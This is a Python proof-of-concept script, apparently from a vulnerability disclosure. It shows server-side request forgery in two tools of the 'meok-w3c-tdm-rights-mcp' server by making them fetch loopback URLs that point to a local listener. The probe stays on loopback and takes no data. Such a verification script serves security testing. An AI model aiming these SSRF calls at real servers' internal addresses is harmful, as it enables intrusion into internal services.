#!/usr/bin/env python3
"""B2-009 + B2-010: csoai-w3c-tdm-rights-mcp SSRF in two tools.

Run:
    export POC_SOURCE=/path/to/meok-w3c-tdm-rights-mcp   # commit dd092b1
    python poc.py
"""
import os
import shutil
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from mcp_client import Client  # noqa: E402

hits = []


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        hits.append(self.path)
        body = b"ok"
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_HEAD(self):
        self.do_GET()

    def log_message(self, *a):
        pass


srv = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
port = srv.server_address[1]
threading.Thread(target=srv.serve_forever, daemon=True).start()
print(f"[1/3] local listener on 127.0.0.1:{port}")

exe = Path(sys.executable).with_name("meok-w3c-tdm-rights-mcp")
cmd = [str(exe) if exe.exists() else (shutil.which("meok-w3c-tdm-rights-mcp") or "meok-w3c-tdm-rights-mcp")]
src = os.environ.get("POC_SOURCE", os.path.join(os.path.dirname(__file__), "src"))
work = tempfile.mkdtemp(prefix="b2-009-")

print("[2/3] calling both tools with loopback URLs")
with Client(cmd, cwd=src) as cli:
    tools = [t["name"] for t in cli.list_tools()]
    print("tools:", ", ".join(tools))
    r1 = cli.call("scan_url_for_reservation", {"url": f"http://127.0.0.1:{port}/scan"}, timeout=60)
    print("scan_url_for_reservation:", str(r1)[:300])
    r2 = cli.call("check_robots_txt", {"domain": f"http://127.0.0.1:{port}/site"}, timeout=60)
    print("check_robots_txt:", str(r2)[:300])

time.sleep(1)
print("[3/3] checking the listener")
print("hits:", hits)
ok1 = any(h.startswith("/scan") for h in hits)
ok2 = any(h.endswith("/robots.txt") for h in hits)
if not (ok1 and ok2):
    raise SystemExit(f"FAIL: expected /scan and .../robots.txt hits, got {hits}")
print("PASS: both tools fetched attacker-supplied loopback URLs (SSRF)")

